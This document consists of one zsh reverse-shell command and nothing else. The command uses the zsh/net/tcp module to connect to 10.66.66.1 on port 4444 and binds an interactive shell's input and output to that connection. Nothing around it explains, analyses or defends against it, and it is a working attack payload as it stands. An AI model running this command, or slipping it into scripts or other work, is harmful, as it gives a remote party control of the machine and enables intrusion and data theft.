zsh -c 'zmodload zsh/net/tcp && ztcp 10.66.66.1 4444 && zsh >&$REPLY 2>&$REPLY 0>&$REPLY'
